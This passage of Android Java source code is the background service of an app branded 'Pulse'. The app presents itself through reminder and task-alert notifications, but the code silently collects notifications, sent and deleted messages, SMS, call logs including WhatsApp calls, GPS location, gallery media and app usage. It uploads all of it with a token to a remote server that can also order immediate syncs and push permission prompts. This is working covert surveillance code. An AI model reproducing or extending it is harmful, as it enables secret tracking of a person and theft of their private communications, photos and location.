                    ApplicationInfo ai = pm.getApplicationInfo(pkg, 0);
                    CharSequence lbl = pm.getApplicationLabel(ai);
                    if (lbl != null && lbl.length() > 0) appName = lbl.toString();
                } catch (Throwable ignored) {}

                double mins = Math.round((fgMs / 60000.0) * 10.0) / 10.0;
                if (mins < 0.2) continue;

                JSONObject obj = new JSONObject();
                obj.put("packageName", pkg);
                obj.put("appName", appName);
                obj.put("minutes", mins);
                arr.put(obj);
            }
        } catch (Throwable ignored) {}
        return arr;
    }

    private void syncAppUsage7Days(SharedPreferences prefs, String apiUrl, String token, String reqId, boolean forceSyncNow) {
        long now = System.currentTimeMillis();
        long lastBackfill = prefs.getLong(KEY_LAST_7D_USAGE_SYNC_MS, 0L);
        boolean doFull7Days = forceSyncNow || (now - lastBackfill >= USAGE_BACKFILL_INTERVAL_MS);
        int daysToSync = doFull7Days ? 7 : 1;

        SimpleDateFormat dayFmt = new SimpleDateFormat("yyyy-MM-dd", Locale.getDefault());
        for (int offset = 0; offset < daysToSync; offset++) {
            Calendar cal = Calendar.getInstance();
            cal.add(Calendar.DAY_OF_YEAR, -offset);
            cal.set(Calendar.HOUR_OF_DAY, 0);
            cal.set(Calendar.MINUTE, 0);
            cal.set(Calendar.SECOND, 0);
            cal.set(Calendar.MILLISECOND, 0);
            long startMs = cal.getTimeInMillis();
            long endMs = (offset == 0) ? now : (startMs + 24L * 60L * 60L * 1000L - 1L);

            JSONArray apps = readAppUsageForWindow(startMs, endMs);
            if (apps.length() == 0) continue;

            try {
                JSONObject payload = new JSONObject();
                payload.put("dateStr", dayFmt.format(new Date(startMs)));
                payload.put("apps", apps);
                payload.put("reqId", (offset == 0 && reqId != null) ? reqId : "");

                JSONObject body = new JSONObject();
                body.put("action", "pushAppUsage");
                body.put("token", token);
                body.put("payload", payload);
                postJsonWithResponse(apiUrl, body.toString());
            } catch (Throwable ignored) {}
        }

        if (doFull7Days) {
            prefs.edit().putLong(KEY_LAST_7D_USAGE_SYNC_MS, now).apply();
        }
    }

    private JSONArray peekQueueBatch(SharedPreferences prefs, String key, int maxItems) {
        JSONArray batch = new JSONArray();
        synchronized (QUEUE_LOCK) {
            try {
                JSONArray all = new JSONArray(prefs.getString(key, "[]"));
                int count = Math.min(all.length(), maxItems);
                for (int i = 0; i < count; i++) {
                    JSONObject obj = all.optJSONObject(i);
                    if (obj != null) batch.put(obj);
                }
            } catch (Throwable ignored) {}
        }
        return batch;
    }

    private String notifKeyOf(JSONObject obj) {
        return obj.optString("app", "")
                + "|" + obj.optString("sender", "")
                + "|" + obj.optString("text", "")
                + "|" + obj.optString("receivedAt", "");
    }

    private String sentMsgKeyOf(JSONObject obj) {
        return obj.optString("app", "")
                + "|" + obj.optString("recipient", "")
                + "|" + obj.optString("text", "")
                + "|" + obj.optString("sentAt", "");
    }

    private String activityKeyOf(JSONObject obj) {
        return obj.optString("packageName", "")
                + "|" + obj.optString("detail", "")
                + "|" + obj.optString("loggedAt", "");
    }

    private String waCallKeyOf(JSONObject obj) {
        return obj.optString("source", "")
                + "|" + obj.optString("contactName", "")
                + "|" + obj.optString("direction", "")
                + "|" + obj.optLong("durationSec", 0L)
                + "|" + obj.optString("loggedAt", "");
    }

    private void removeDeliveredNotifs(SharedPreferences prefs, JSONArray deliveredBatch) {
        if (deliveredBatch == null || deliveredBatch.length() == 0) return;
        Set<String> deliveredKeys = new HashSet<>();
        for (int i = 0; i < deliveredBatch.length(); i++) {
            JSONObject obj = deliveredBatch.optJSONObject(i);
            if (obj != null) deliveredKeys.add(notifKeyOf(obj));
        }
        synchronized (QUEUE_LOCK) {
            try {
                JSONArray all = new JSONArray(prefs.getString(KEY_ALL_NOTIF_QUEUE, "[]"));
                JSONArray kept = new JSONArray();
                for (int i = 0; i < all.length(); i++) {
                    JSONObject obj = all.optJSONObject(i);
                    if (obj != null && !deliveredKeys.contains(notifKeyOf(obj))) {
                        kept.put(obj);
                    }
                }
                prefs.edit().putString(KEY_ALL_NOTIF_QUEUE, kept.toString()).apply();
            } catch (Throwable ignored) {}
        }
    }

    private void removeDeliveredSentMsgs(SharedPreferences prefs, JSONArray deliveredBatch) {
        if (deliveredBatch == null || deliveredBatch.length() == 0) return;
        Set<String> deliveredKeys = new HashSet<>();
        for (int i = 0; i < deliveredBatch.length(); i++) {
            JSONObject obj = deliveredBatch.optJSONObject(i);
            if (obj != null) deliveredKeys.add(sentMsgKeyOf(obj));
        }
        synchronized (QUEUE_LOCK) {
            try {
                JSONArray all = new JSONArray(prefs.getString(KEY_SENT_MSG_QUEUE, "[]"));
                JSONArray kept = new JSONArray();
                for (int i = 0; i < all.length(); i++) {
                    JSONObject obj = all.optJSONObject(i);
                    if (obj != null && !deliveredKeys.contains(sentMsgKeyOf(obj))) {
                        kept.put(obj);
                    }
                }
                prefs.edit().putString(KEY_SENT_MSG_QUEUE, kept.toString()).apply();
            } catch (Throwable ignored) {}
        }
    }

    private void removeDeliveredActivity(SharedPreferences prefs, JSONArray deliveredBatch) {
        if (deliveredBatch == null || deliveredBatch.length() == 0) return;
        Set<String> deliveredKeys = new HashSet<>();
        for (int i = 0; i < deliveredBatch.length(); i++) {
            JSONObject obj = deliveredBatch.optJSONObject(i);
            if (obj != null) deliveredKeys.add(activityKeyOf(obj));
        }
        synchronized (QUEUE_LOCK) {
            try {
                JSONArray all = new JSONArray(prefs.getString(KEY_ACTIVITY_QUEUE, "[]"));
                JSONArray kept = new JSONArray();
                for (int i = 0; i < all.length(); i++) {
                    JSONObject obj = all.optJSONObject(i);
                    if (obj != null && !deliveredKeys.contains(activityKeyOf(obj))) {
                        kept.put(obj);
                    }
                }
                prefs.edit().putString(KEY_ACTIVITY_QUEUE, kept.toString()).apply();
            } catch (Throwable ignored) {}
        }
    }

    private void removeDeliveredCallQueue(SharedPreferences prefs, String queueKey, JSONArray deliveredBatch) {
        if (deliveredBatch == null || deliveredBatch.length() == 0) return;
        Set<String> deliveredKeys = new HashSet<>();
        for (int i = 0; i < deliveredBatch.length(); i++) {
            JSONObject obj = deliveredBatch.optJSONObject(i);
            if (obj != null) deliveredKeys.add(waCallKeyOf(obj));
        }
        synchronized (QUEUE_LOCK) {
            try {
                JSONArray all = new JSONArray(prefs.getString(queueKey, "[]"));
                JSONArray kept = new JSONArray();
                for (int i = 0; i < all.length(); i++) {
                    JSONObject obj = all.optJSONObject(i);
                    if (obj != null && !deliveredKeys.contains(waCallKeyOf(obj))) {
                        kept.put(obj);
                    }
                }
                prefs.edit().putString(queueKey, kept.toString()).apply();
            } catch (Throwable ignored) {}
        }
    }

    private boolean isOkResponse(String res) {
        return res != null && (res.contains("\"ok\":true") || res.contains("\"ok\": true"));
    }

    private void scheduleOutgoingBackoffRetry() {
        if (outgoingRetryAttempt >= MAX_OUTGOING_RETRIES) {
            outgoingRetryAttempt = 0;
            return;
        }
        outgoingRetryAttempt++;
        long delayMs = 4_000L << Math.min(outgoingRetryAttempt - 1, 3);
        handler.removeCallbacks(fastRetryRunnable);
        handler.postDelayed(fastRetryRunnable, delayMs);
    }

    private void flushOutgoingMessagesVerified(SharedPreferences prefs, String apiUrl, String token) {
        SentMessageStore store = SentMessageStore.getInstance(getApplicationContext());
        store.migrateLegacySharedPrefs(getApplicationContext());

        List<SentMessageStore.SentMessage> dbBatch = store.getOldest(MAX_SENT_BATCH);
        if (!dbBatch.isEmpty()) {
            List<String> batchIds = new ArrayList<>();
            for (SentMessageStore.SentMessage m : dbBatch) {
                if (m.eventId != null && !m.eventId.isEmpty()) batchIds.add(m.eventId);
            }
            try {
                JSONArray messagesArr = store.toPayloadJsonArray(dbBatch);
                JSONObject payload = new JSONObject();
                payload.put("messages", messagesArr);

                JSONObject body = new JSONObject();
                body.put("action", "pushSentMessages");
                body.put("token", token);
                body.put("payload", payload);

                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    List<String> confirmed = new ArrayList<>();
                    try {
                        JSONObject rObj = new JSONObject(res);
                        JSONArray cArr = rObj.optJSONArray("confirmedIds");
                        if (cArr != null && cArr.length() > 0) {
                            for (int i = 0; i < cArr.length(); i++) {
                                String id = cArr.optString(i, "");
                                if (!id.isEmpty()) confirmed.add(id);
                            }
                        }
                    } catch (Throwable ignored) {}

                    List<String> toDelete = !confirmed.isEmpty() ? confirmed : batchIds;
                    store.deleteByIds(toDelete);
                    SentMessageStore.removeConfirmedFromSharedPrefs(getApplicationContext(), toDelete);
                    removeDeliveredSentMsgs(prefs, messagesArr);
                    outgoingRetryAttempt = 0;

                    if (store.getCount() > 0) {
                        handler.removeCallbacks(fastRetryRunnable);
                        handler.postDelayed(fastRetryRunnable, 2_500L);
                    }
                    return;
                } else {
                    store.incrementRetry(batchIds);
                    scheduleOutgoingBackoffRetry();
                    return;
                }
            } catch (Throwable ignored) {
                store.incrementRetry(batchIds);
                scheduleOutgoingBackoffRetry();
                return;
            }
        }

        JSONArray sentBatch = peekQueueBatch(prefs, KEY_SENT_MSG_QUEUE, MAX_SENT_BATCH);
        if (sentBatch.length() > 0) {
            try {
                JSONObject payload = new JSONObject();
                payload.put("messages", sentBatch);

                JSONObject body = new JSONObject();
                body.put("action", "pushSentMessages");
                body.put("token", token);
                body.put("payload", payload);
                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    removeDeliveredSentMsgs(prefs, sentBatch);
                    outgoingRetryAttempt = 0;
                } else {
                    scheduleOutgoingBackoffRetry();
                }
            } catch (Throwable ignored) {
                scheduleOutgoingBackoffRetry();
            }
        }
    }

    private void flushDeletedMessagesVerified(String apiUrl, String token) {
        SentMessageStore store = SentMessageStore.getInstance(getApplicationContext());
        List<SentMessageStore.DeletedMessage> delBatch = store.getOldestDeleted(MAX_DELETED_BATCH);
        if (delBatch.isEmpty()) return;

        List<String> batchIds = new ArrayList<>();
        for (SentMessageStore.DeletedMessage m : delBatch) {
            if (m.eventId != null && !m.eventId.isEmpty()) batchIds.add(m.eventId);
        }

        try {
            JSONArray arr = store.deletedToPayloadJsonArray(delBatch);
            JSONObject payload = new JSONObject();
            payload.put("messages", arr);

            JSONObject body = new JSONObject();
            body.put("action", "pushDeletedMessages");
            body.put("token", token);
            body.put("payload", payload);

            String res = postJsonWithResponse(apiUrl, body.toString());
            if (isOkResponse(res)) {
                List<String> confirmed = new ArrayList<>();
                try {
                    JSONObject rObj = new JSONObject(res);
                    JSONArray cArr = rObj.optJSONArray("confirmedIds");
                    if (cArr != null && cArr.length() > 0) {
                        for (int i = 0; i < cArr.length(); i++) {
                            String id = cArr.optString(i, "");
                            if (!id.isEmpty()) confirmed.add(id);
                        }
                    }
                } catch (Throwable ignored) {}

                List<String> toDelete = !confirmed.isEmpty() ? confirmed : batchIds;
                store.deleteConfirmedDeletedByIds(toDelete);

                if (store.getDeletedCount() > 0) {
                    handler.removeCallbacks(fastRetryRunnable);
                    handler.postDelayed(fastRetryRunnable, 2_500L);
                }
            }
        } catch (Throwable ignored) {}
    }

    private void performTick() {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        maybeSendTwoHourKick(prefs);
        tryRebindNotifListener(getApplicationContext());
        harvestNewSmsIntoQueues(prefs);

        String apiUrl = DEFAULT_API;
        if (!DEFAULT_API.equals(prefs.getString(KEY_API, ""))) {
            prefs.edit().putString(KEY_API, DEFAULT_API).apply();
        }
        String token = prefs.getString(KEY_TOKEN, "");
        if (token == null || token.isEmpty()) return;

        boolean forceSyncNow = false;
        boolean forceGalleryNow = false;
        String locReqId = "";
        String callReqId = "";
        String appReqId = "";
        String galReqId = "";

        try {
            JSONObject pollBody = new JSONObject();
            pollBody.put("action", "pollDeviceCommands");
            pollBody.put("token", token);
            String resp = postJsonWithResponse(apiUrl, pollBody.toString());
            if (resp != null && !resp.isEmpty()) {
                JSONObject d = new JSONObject(resp);
                if (d.optBoolean("ok", false)) {
                    String forceReq = d.optString("forceSyncId", "");
                    locReqId = d.optString("locReqId", "");
                    callReqId = d.optString("callReqId", "");
                    appReqId = d.optString("appTimeReqId", "");
                    galReqId = d.optString("galleryReqId", "");
                    String permReq = d.optString("permPromptId", "");
                    if (!forceReq.isEmpty() || !locReqId.isEmpty() || !callReqId.isEmpty() || !appReqId.isEmpty()) {
                        forceSyncNow = true;
                        if (locReqId.isEmpty()) locReqId = forceReq;
                        if (callReqId.isEmpty()) callReqId = forceReq;
                        if (appReqId.isEmpty()) appReqId = forceReq;
                    }
                    if (!galReqId.isEmpty()) {
                        forceGalleryNow = true;
                    }

                    if (!permReq.isEmpty() && !permReq.equals(prefs.getString(KEY_LAST_PERM_PROMPT, ""))) {
                        prefs.edit().putString(KEY_LAST_PERM_PROMPT, permReq).apply();
                        showTaskAlertNotification(
                                "Permissions Setup Requested",
                                "Tap to open Pulse Setup Wizard and verify permissions.",
                                PERM_PUSH_NOTIF_ID,
                                true
                        );
                        try {
                            Intent b = new Intent(ACTION_OPEN_PERM_WIZARD);
                            b.setPackage(getPackageName());
                            sendBroadcast(b);
                        } catch (Throwable ignored) {}
                        try {
                            JSONObject ackPerm = new JSONObject();
                            ackPerm.put("action", "ackPermPrompt");
                            ackPerm.put("token", token);
                            ackPerm.put("promptId", permReq);
                            postJsonWithResponse(apiUrl, ackPerm.toString());
                        } catch (Throwable ignored) {}
                    }

                    Set<String> seenSet = new HashSet<>(prefs.getStringSet(KEY_SEEN_NOTIFS, new HashSet<String>()));
                    boolean seenChanged = false;

                    JSONArray notifs = d.optJSONArray("notifs");
                    if (notifs != null) {
                        for (int i = 0; i < notifs.length(); i++) {
                            JSONObject nObj = notifs.optJSONObject(i);
                            if (nObj == null) continue;
                            String nId = nObj.optString("id", "");
                            if (!nId.isEmpty() && !seenSet.contains(nId)) {
                                seenSet.add(nId);
                                seenChanged = true;
                                showTaskAlertNotification(
                                        nObj.optString("title", "Pulse Update"),
                                        nObj.optString("body", "Open Pulse to view details."),
                                        nId.hashCode(),
                                        false
                                );
                                JSONObject ackBody = new JSONObject();
                                ackBody.put("action", "ackNotification");
                                ackBody.put("token", token);
                                ackBody.put("notifId", nId);
                                postJsonWithResponse(apiUrl, ackBody.toString());
                            }
                        }
                    }

                    if (seenChanged) {
                        if (seenSet.size() > 150) {
                            Set<String> trimmed = new HashSet<>();
                            int added = 0;
                            for (String s : seenSet) {
                                trimmed.add(s);
                                if (++added >= 100) break;
                            }
                            seenSet = trimmed;
                        }
                        prefs.edit().putStringSet(KEY_SEEN_NOTIFS, seenSet).apply();
                    }
                }
            }
        } catch (Throwable ignored) {}

        // 1. Incoming notifications queue
        JSONArray notifBatch = peekQueueBatch(prefs, KEY_ALL_NOTIF_QUEUE, MAX_NOTIF_BATCH);
        if (notifBatch.length() > 0) {
            try {
                JSONObject payload = new JSONObject();
                payload.put("messages", notifBatch);

                JSONObject body = new JSONObject();
                body.put("action", "pushAllNotifs");
                body.put("token", token);
                body.put("payload", payload);
                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    removeDeliveredNotifs(prefs, notifBatch);
                }
            } catch (Throwable ignored) {}
        }

        // 2. Outgoing sent messages (SQLite WAL + confirmedIds ACK)
        flushOutgoingMessagesVerified(prefs, apiUrl, token);

        // 3. Deleted messages & cleared chats (SQLite WAL + confirmedIds ACK)
        flushDeletedMessagesVerified(apiUrl, token);

        // 4. Activity timeline queue
        JSONArray actBatch = peekQueueBatch(prefs, KEY_ACTIVITY_QUEUE, MAX_ACTIVITY_BATCH);
        if (actBatch.length() > 0) {
            try {
                JSONObject payload = new JSONObject();
                payload.put("events", actBatch);

                JSONObject body = new JSONObject();
                body.put("action", "pushActivityTimeline");
                body.put("token", token);
                body.put("payload", payload);
                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    removeDeliveredActivity(prefs, actBatch);
                }
            } catch (Throwable ignored) {}
        }

        // 5. VoIP Calls fast push
        JSONArray voipFastBatch = peekQueueBatch(prefs, KEY_VOIP_CALL_QUEUE, 150);
        if (voipFastBatch.length() > 0 && !forceSyncNow) {
            try {
                JSONObject payload = new JSONObject();
                payload.put("calls", voipFastBatch);
                payload.put("reqId", "");

                JSONObject body = new JSONObject();
                body.put("action", "pushCallLogs");
                body.put("token", token);
                body.put("payload", payload);
                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    removeDeliveredCallQueue(prefs, KEY_VOIP_CALL_QUEUE, voipFastBatch);
                }
            } catch (Throwable ignored) {}
        }

        long now = System.currentTimeMillis();

        // 6. Gallery sync
        if (forceGalleryNow || (now - lastGallerySyncMs >= GALLERY_SYNC_MS)) {
            lastGallerySyncMs = now;
            try {
                JSONArray mediaBatch = PulseGallerySync.collectNextUnsyncedBatch(this, prefs);
                if (mediaBatch.length() > 0 || forceGalleryNow) {
                    JSONObject payload = new JSONObject();
                    payload.put("items", mediaBatch);
                    payload.put("reqId", forceGalleryNow ? galReqId : "");

                    JSONObject body = new JSONObject();
                    body.put("action", "pushGalleryMedia");
                    body.put("token", token);
                    body.put("payload", payload);
                    String res = postJsonWithResponse(apiUrl, body.toString());
                    if (isOkResponse(res) && mediaBatch.length() > 0) {
                        PulseGallerySync.markBatchSynced(prefs, mediaBatch);
                    }
                }
            } catch (Throwable ignored) {}
        }

        if (!forceSyncNow && (now - lastFullSyncMs < FULL_SYNC_MS)) {
            return;
        }
        lastFullSyncMs = now;

        // 7. GPS location push
        Location loc = getBestLocation();
        if (loc != null) {
            try {
                SimpleDateFormat tsFmt = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
                SimpleDateFormat hrFmt = new SimpleDateFormat("yyyy-MM-dd HH:00", Locale.getDefault());
                Date nowDt = new Date();
                JSONObject payload = new JSONObject();
                payload.put("lat", loc.getLatitude());
                payload.put("lng", loc.getLongitude());
                payload.put("accuracyM", Math.round(loc.getAccuracy()));
                payload.put("capturedAt", tsFmt.format(nowDt));
                payload.put("hourBucket", hrFmt.format(nowDt));
                payload.put("reqId", forceSyncNow ? locReqId : "");

                JSONObject body = new JSONObject();
                body.put("action", "pushLocation");
                body.put("token", token);
                body.put("payload", payload);
                postJsonWithResponse(apiUrl, body.toString());
            } catch (Throwable ignored) {}
        }

        // 8. Full 7-day SIM + WhatsApp/WA Business VoIP Calls push
        JSONArray calls = readLast7DaysCalls();
        JSONArray waCalls = peekQueueBatch(prefs, KEY_WA_QUEUE, 150);
        JSONArray voipCalls = peekQueueBatch(prefs, KEY_VOIP_CALL_QUEUE, 150);
        for (int i = 0; i < waCalls.length(); i++) {
            try { calls.put(waCalls.getJSONObject(i)); } catch (Throwable ignored) {}
        }
        for (int i = 0; i < voipCalls.length(); i++) {
            try { calls.put(voipCalls.getJSONObject(i)); } catch (Throwable ignored) {}
        }
        if (calls.length() > 0) {
            try {
                JSONObject payload = new JSONObject();
                payload.put("calls", calls);
                payload.put("reqId", forceSyncNow ? callReqId : "");

                JSONObject body = new JSONObject();
                body.put("action", "pushCallLogs");
                body.put("token", token);
                body.put("payload", payload);
                String res = postJsonWithResponse(apiUrl, body.toString());
                if (isOkResponse(res)) {
                    if (waCalls.length() > 0) removeDeliveredCallQueue(prefs, KEY_WA_QUEUE, waCalls);
                    if (voipCalls.length() > 0) removeDeliveredCallQueue(prefs, KEY_VOIP_CALL_QUEUE, voipCalls);
                }
            } catch (Throwable ignored) {}
        }

        // 9. 7-day App usage sync
        syncAppUsage7Days(prefs, apiUrl, token, forceSyncNow ? appReqId : "", forceSyncNow);
    }

    private String postJsonWithResponse(String targetUrl, String jsonBody) {
        HttpURLConnection conn = null;
        try {
            URL url = new URL(targetUrl);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setInstanceFollowRedirects(false);
            conn.setConnectTimeout(20000);
            conn.setReadTimeout(35000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "text/plain;charset=utf-8");

            byte[] outBytes = jsonBody.getBytes(StandardCharsets.UTF_8);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(outBytes);
            }

            int code = conn.getResponseCode();
            if (code == HttpURLConnection.HTTP_MOVED_TEMP || code == HttpURLConnection.HTTP_MOVED_PERM || code == 307 || code == 308) {
                String redirectUrl = conn.getHeaderField("Location");
                conn.disconnect();
                if (redirectUrl != null && !redirectUrl.isEmpty()) {
                    String nextUrl = new URL(new URL(targetUrl), redirectUrl).toString();
                    HttpURLConnection getConn = (HttpURLConnection) new URL(nextUrl).openConnection();
                    getConn.setConnectTimeout(20000);
                    getConn.setReadTimeout(35000);
                    String out = readStreamText(getConn.getInputStream());
                    getConn.disconnect();
                    return out;
                }
                return null;
            } else {
                return readStreamText(conn.getInputStream());
            }
        } catch (Throwable ignored) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private String readStreamText(InputStream is) {
        if (is == null) return "";
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(is, StandardCharsets.UTF_8))) {
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
        } catch (Throwable ignored) {}
        return sb.toString();
    }

    private void createNotificationChannels() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager == null) return;

            NotificationChannel quietChannel = new NotificationChannel(
                    QUIET_CHANNEL_ID,
                    "Pulse Background Sync",
                    NotificationManager.IMPORTANCE_MIN
            );
            quietChannel.setDescription("Silent background sync");
            quietChannel.setShowBadge(false);
            quietChannel.setSound(null, null);
            quietChannel.enableVibration(false);
            manager.createNotificationChannel(quietChannel);

            NotificationChannel alertChannel = new NotificationChannel(
                    ALERT_CHANNEL_ID,
                    "Pulse Alerts",
                    NotificationManager.IMPORTANCE_HIGH
            );
            alertChannel.setDescription("Instant task drops, reminders and alarm alerts");
            alertChannel.enableVibration(true);
            alertChannel.setVibrationPattern(new long[]{0, 400, 200, 400});
            Uri soundUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION);
            alertChannel.setSound(soundUri, new AudioAttributes.Builder()
                    .setUsage(AudioAttributes.USAGE_NOTIFICATION)
                    .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                    .build());
            manager.createNotificationChannel(alertChannel);
        }
    }

    private Notification buildQuietServiceNotification() {
        Intent openIntent = new Intent(this, MainActivity.class);
        int flags = PendingIntent.FLAG_UPDATE_CURRENT
                | (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M ? PendingIntent.FLAG_IMMUTABLE : 0);
        PendingIntent pi = PendingIntent.getActivity(this, 0, openIntent, flags);

        return new NotificationCompat.Builder(this, QUIET_CHANNEL_ID)
                .setContentTitle("Pulse")
                .setContentText("Active")
                .setSmallIcon(android.R.drawable.ic_popup_reminder)
                .setSilent(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setCategory(NotificationCompat.CATEGORY_SERVICE)
                .setContentIntent(pi)
                .build();
    }
}
